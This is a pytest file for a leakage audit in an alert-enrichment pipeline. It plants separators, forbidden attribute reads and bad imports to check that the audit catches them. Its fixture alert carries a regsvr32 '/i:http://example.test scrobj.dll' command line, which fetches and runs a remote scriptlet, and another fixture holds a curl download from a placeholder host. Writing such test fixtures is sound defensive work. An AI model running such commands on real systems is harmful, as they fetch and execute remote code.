"""Tests for the leakage guard (step 2.13).

An audit that cannot fail is not an audit. Most of what follows plants the thing
the guard is supposed to catch and checks that it is caught: a module that reads
`origin`, a module that imports the audit itself, a docstring that silently turns
a Windows path into a tab, a piece of evidence that appears on every look-alike
and on nothing else. The corpus tests at the end then pin what the guard actually
reports on the real 158 bundles.
"""

from __future__ import annotations

import json
from datetime import datetime, timezone

import pytest

from enrich import canon, leakage, paths
from enrich.leakage import (
    ENRICHMENT_PATH,
    FORBIDDEN_ACCESS,
    OFF_PATH,
    alert_features,
    binary_features,
    numeric_features,
    separability,
)
from enrich.models import (
    ALERT_INPUT,
    Assertion,
    BundleRecord,
    EvidenceBundle,
    EvidenceCandidate,
    EvidenceKind,
    EvidenceSource,
    Operator,
    SafeAlert,
)

needs_bundles = pytest.mark.skipif(
    not paths.BUNDLES.is_file(),
    reason="bundles not built yet - run: python -m enrich build")


# --------------------------------------------------------------------------- #
# Fixtures
# --------------------------------------------------------------------------- #

def a_record(alert_id: str, statements=("The rule looks for something in particular.",),
             command: str = "regsvr32.exe /s /i:http://example.test scrobj.dll",
             host: str = "WORKSTATION5.example.local",
             kind: EvidenceKind = EvidenceKind.RULE_INTENT) -> BundleRecord:
    alert = SafeAlert(
        alert_id=alert_id,
        rule={"rule_id": "r1", "title": "Something Fired", "level": "high", "tags": ()},
        timestamp=datetime(2020, 7, 22, 3, 27, 53, tzinfo=timezone.utc),
        host=host,
        user=None,
        event={"Image": "C:\\Windows\\System32\\regsvr32.exe", "CommandLine": command},
    )
    candidates = [
        EvidenceCandidate(
            kind=kind,
            statement=statement,
            assertions=(Assertion(subject="alert.host", operator=Operator.PRESENT),),
            source=EvidenceSource(enricher="test_enricher", enricher_version=1,
                                  inputs=(ALERT_INPUT,)),
        )
        for statement in statements
    ]
    bundle = EvidenceBundle(alert=alert, items=canon.assign_ids(candidates))
    return canon.make_record(bundle)


def a_corpus(real: int = 20, lookalike: int = 4, **lookalike_kwargs):
    records, origins = [], {}
    for index in range(real):
        alert_id = f"A-{index:012x}"
        records.append(a_record(alert_id))
        origins[alert_id] = "real"
    for index in range(lookalike):
        alert_id = f"A-f{index:011x}"
        records.append(a_record(alert_id, **lookalike_kwargs))
        origins[alert_id] = "lookalike"
    return records, origins


# --------------------------------------------------------------------------- #
# The module classification
# --------------------------------------------------------------------------- #

def test_the_audit_itself_is_off_the_enrichment_path():
    assert "leakage.py" in OFF_PATH
    assert "leakage.py" not in ENRICHMENT_PATH


SCRATCH_MODULE = paths.PROJECT_ROOT / "enrich" / "_scratch_for_a_test.py"


def test_every_module_under_enrich_is_classified():
    present = {path.relative_to(paths.PROJECT_ROOT / "enrich").as_posix()
               for path in (paths.PROJECT_ROOT / "enrich").rglob("*.py")
               if "__pycache__" not in path.parts}
    classified = set(ENRICHMENT_PATH) | set(OFF_PATH)
    stray = sorted(present - classified)
    # Named explicitly, because an UNTRACKED leftover produces exactly this failure and the
    # bare set comparison gives no hint where it came from. test_an_unclassified_module_is_reported
    # below writes SCRATCH_MODULE and removes it again; an interrupted run leaves it behind, and
    # then this test fails on a file nobody wrote deliberately.
    assert not stray, (
        f"unclassified module(s) under enrich/: {stray}. "
        f"If {SCRATCH_MODULE.name} is among them it is a leftover from an interrupted test run, "
        f"not a real module - delete it and re-run. Otherwise classify it in leakage.py.")
    assert not sorted(classified - present), (
        f"classified but missing from enrich/: {sorted(classified - present)}")


def test_an_unclassified_module_is_reported(tmp_path, monkeypatch):
    # Refuse to run if the file is already there. Writing over it would be harmless, but the
    # unlink in the finally block would then delete a file this test did not create - which is
    # how the evidence for the failure above quietly disappears before anyone can look at it.
    assert not SCRATCH_MODULE.exists(), (
        f"{SCRATCH_MODULE} already exists - a leftover from an interrupted run of this test. "
        f"Delete it and re-run; this test will not remove a file it did not create.")
    SCRATCH_MODULE.write_text("x = 1\n", encoding="utf-8")
    try:
        found = {finding.check: finding for finding in leakage.source_checks()}
        check = "every module under enrich/ is classified as on or off the build path"
        assert not found[check].ok
        assert SCRATCH_MODULE.name in found[check].detail
    finally:
        SCRATCH_MODULE.unlink()


# --------------------------------------------------------------------------- #
# The forbidden-attribute scan
# --------------------------------------------------------------------------- #

@pytest.mark.parametrize("line", [
    "    return alert.origin",
    "  key = alert.provenance.dataset",
    "x = record.derived_from",
    "if a . template_id:",
    "value = alert.label",
])
def test_reading_a_forbidden_attribute_is_caught(line):
    assert FORBIDDEN_ACCESS.search(line)


@pytest.mark.parametrize("line", [
    '    FORBIDDEN_KEYS = frozenset({"origin", "provenance"})',
    '    spec = ALLOWED_BY_NAME["OriginalFileName"]',
    "    name = event['OriginalFileName']",
    "    # origin must never be read",
])
def test_declaring_a_forbidden_name_is_not_reading_it(line):
    """models.py and paths.py both name these fields in order to ban them. A word
    scan would fail on the very files that enforce the rule."""
    assert not FORBIDDEN_ACCESS.search(line)


def test_the_real_enrichment_modules_pass_the_attribute_scan():
    found = {finding.check: finding for finding in leakage.source_checks()}
    check = "no module on the build path reads a forbidden attribute"
    assert found[check].ok, found[check].detail


# --------------------------------------------------------------------------- #
# The import check
# --------------------------------------------------------------------------- #

def test_the_import_check_ignores_a_path_constant():
    """paths.py declares LEAKAGE_REPORT. A word scan read that as an import and
    failed the build the first time this ran."""
    found = {finding.check: finding for finding in leakage.source_checks()}
    check = "no module on the build path imports the leakage audit, which reads origin"
    assert found[check].ok, found[check].detail
    assert "LEAKAGE_REPORT" in (paths.PROJECT_ROOT / "enrich" / "paths.py").read_text(
        encoding="utf-8")


def test_an_actual_import_of_the_audit_is_caught(monkeypatch):
    real_source = leakage._module_source

    def fake(name):
        if name == "assemble.py":
            return "from enrich import leakage\n"
        return real_source(name)

    monkeypatch.setattr(leakage, "_module_source", fake)
    found = {finding.check: finding for finding in leakage.source_checks()}
    check = "no module on the build path imports the leakage audit, which reads origin"
    assert not found[check].ok
    assert "assemble.py" in found[check].detail


# --------------------------------------------------------------------------- #
# The syntax-warning check
# --------------------------------------------------------------------------- #

def test_a_windows_path_in_an_ordinary_docstring_is_caught(monkeypatch):
    r"""The bug this was written for: `C:\temp` in a non-raw string is a tab."""
    real_source = leakage._module_source

    def fake(name):
        if name == "render.py":
            return '"""A path like C:\\temp and C:\\Windows."""\n'
        return real_source(name)

    monkeypatch.setattr(leakage, "_module_source", fake)
    found = {finding.check: finding for finding in leakage.source_checks()}
    check = "no module compiles with a syntax warning"
    # Python only began warning about these in 3.12; on an older interpreter the
    # check cannot fire, and saying so is better than a test that quietly passes.
    import sys
    if sys.version_info < (3, 12):
        pytest.skip("invalid escape sequences only warn from Python 3.12")
    assert not found[check].ok


def test_no_module_carries_a_control_character_in_its_docstring():
    """The same bug, caught a second way, so it is detected on every Python."""
    import importlib

    for name in ENRICHMENT_PATH + OFF_PATH:
        module_name = "enrich." + name.removesuffix(".py").replace("/", ".")
        doc = importlib.import_module(module_name).__doc__ or ""
        assert "\t" not in doc, f"{name}: a tab in the docstring means an escape was parsed"


# --------------------------------------------------------------------------- #
# The runtime audit hook
# --------------------------------------------------------------------------- #

def test_the_audit_hook_records_a_file_that_was_opened(tmp_path):
    target = tmp_path / "witness.txt"
    target.write_text("hello", encoding="utf-8")
    with leakage.OPENS as tape:
        target.read_text(encoding="utf-8")
    assert any(str(target) in name for name in tape.paths)


def test_the_audit_hook_records_nothing_when_it_is_not_recording(tmp_path):
    target = tmp_path / "witness.txt"
    target.write_text("hello", encoding="utf-8")
    with leakage.OPENS:
        pass
    target.read_text(encoding="utf-8")
    assert not any(str(target) in name for name in leakage.OPENS.paths)


# --------------------------------------------------------------------------- #
# Feature enumeration
# --------------------------------------------------------------------------- #

def test_binary_features_cover_the_things_a_model_can_read():
    kinds = {kind for kind, _ in binary_features(a_record("A-000000000001"))}
    assert kinds == {"kind", "statement", "enricher", "input", "field",
                     "rule", "host", "level", "withheld"}


def test_alert_features_break_values_into_tokens():
    found = alert_features(a_record("A-000000000001"))
    tokens = {token for kind, token in found if kind == "token"}
    assert any("example.test" in token for token in tokens)
    assert "regsvr32.exe" in tokens
    assert ("field", "CommandLine") in found


def test_a_value_longer_than_the_token_cap_is_not_a_feature():
    blob = "A" * (leakage.MAX_TOKEN_CHARS + 10)
    found = alert_features(a_record("A-000000000001", command=blob))
    assert not any(token == blob.casefold() for kind, token in found if kind == "token")


def test_numeric_features_include_counts_and_lengths():
    found = numeric_features(a_record("A-000000000001"))
    assert found[("total", "items")] == 1
    assert found[("chars", "bare")] > 0
    assert found[("chars", "evidence")] > found[("chars", "bare")]


# --------------------------------------------------------------------------- #
# Separability
# --------------------------------------------------------------------------- #

def test_a_corpus_with_nothing_to_find_reports_nothing():
    records, origins = a_corpus()
    measured = separability(records, origins)
    assert measured["counts"] == {"real": 20, "lookalike": 4}
    assert measured["binary"]["perfect_separators"] == []
    assert measured["numeric"]["disjoint_ranges"] == []


def test_a_planted_perfect_separator_is_found():
    """Every look-alike carries one statement no real alert has, and vice versa:
    exactly the failure rule L6 forbids."""
    records, origins = a_corpus(
        lookalike_kwargs := {}, ) if False else a_corpus(
        20, 4, statements=("This sentence appears on look-alikes and nowhere else.",))
    measured = separability(records, origins)
    features = [entry["feature"] for entry in measured["binary"]["perfect_separators"]]
    assert any("look-alikes and nowhere else" in feature for feature in features)


def test_a_planted_separator_is_attributed_to_enrichment_when_the_alert_is_identical():
    records, origins = a_corpus(
        20, 4, statements=("This sentence appears on look-alikes and nowhere else.",))
    measured = separability(records, origins)
    entry = next(entry for entry in measured["binary"]["perfect_separators"]
                 if "nowhere else" in entry["feature"])
    assert entry["source"] == "added by enrichment"


def test_a_separator_the_alert_already_carried_is_attributed_to_the_alert():
    """A statement quoting a URL only look-alike alerts contain is enrichment
    repeating a corpus artefact, not enrichment inventing a tell. The audit has
    to tell the two apart or every corpus quirk reads as a Module 2 bug."""
    records, origins = a_corpus(
        20, 4,
        command="curl.exe https://patch.example.invalid/kb5001.msu",
        statements=("The command text contains the URL "
                    "https://patch.example.invalid/kb5001.msu.",))
    measured = separability(records, origins)
    entry = next(entry for entry in measured["binary"]["perfect_separators"]
                 if "patch.example.invalid" in entry["feature"])
    assert entry["source"] == "already in the alert"


def test_a_disjoint_numeric_range_is_found():
    records, origins = a_corpus(20, 4, statements=tuple(
        f"Look-alike statement number {n} about this alert." for n in range(9)))
    measured = separability(records, origins)
    features = [entry["feature"] for entry in measured["numeric"]["disjoint_ranges"]]
    assert "total:items" in features


def test_an_overlapping_numeric_range_is_not_a_separator():
    records, origins = a_corpus(20, 4)
    records[0] = a_record(records[0].alert_id, statements=(
        "One extra sentence on a single real alert.", "And a second one here."))
    measured = separability(records, origins)
    assert measured["numeric"]["disjoint_ranges"] == []


def test_the_nearest_neighbour_probe_reports_rather_than_judges():
    records, origins = a_corpus()
    neighbour = separability(records, origins)["nearest_neighbour"]
    assert neighbour["applicable"]
    assert "not thresholded" in neighbour["note"]


# --------------------------------------------------------------------------- #
# The answer key
# --------------------------------------------------------------------------- #

def test_the_audit_reads_origin_from_the_alert_files_not_the_labels():
    origins = leakage.read_origins()
    assert len(origins) == 158
    assert sorted(set(origins.values())) == ["lookalike", "real"]
    assert sum(1 for value in origins.values() if value == "lookalike") == 8


# --------------------------------------------------------------------------- #
# Against the built corpus
# --------------------------------------------------------------------------- #

@pytest.fixture(scope="module")
def report():
    from enrich.assemble import read_bundles
    return leakage.audit(read_bundles(), runtime=True)


@needs_bundles
def test_the_corpus_passes_every_check(report):
    assert report["failed_checks"] == []
    assert report["ok"]


@needs_bundles
def test_nothing_in_a_bundle_separates_real_from_look_alike(report):
    assert report["perfect_separators"] == []
    assert report["separability"]["binary"]["perfect_separators"] == []
    assert report["separability"]["numeric"]["disjoint_ranges"] == []


@needs_bundles
def test_the_breadth_of_the_audit_is_pinned(report):
    """So that a later change cannot quietly narrow what is being checked."""
    assert report["separability"]["binary"]["features_tested"] >= 700
    assert report["separability"]["numeric"]["features_tested"] == 16
    assert len(report["checks"]) == 11


@needs_bundles
def test_no_one_sided_feature_is_added_by_enrichment(report):
    """Three features hold on look-alikes only, all of them a URL the look-alike
    templates put in the alert itself. If this number ever rises, enrichment has
    started inventing a tell."""
    binary = report["separability"]["binary"]
    assert binary["look_alike_only_added_by_enrichment"] == 0
    assert binary["look_alike_only_total"] == 3


@needs_bundles
def test_the_report_is_ascii_and_json(report, tmp_path):
    path = tmp_path / "leakage-report.json"
    leakage.write_report(report, path)
    data = path.read_bytes()
    assert b"\r" not in data
    data.decode("ascii")
    assert json.loads(path.read_text())["ok"] is True


@needs_bundles
def test_the_cli_writes_the_report_and_succeeds(capsys):
    assert leakage.run() == 0
    printed = capsys.readouterr().out
    assert "RESULT: ok" in printed
    assert "perfect separator" in printed
    assert paths.LEAKAGE_REPORT.is_file()
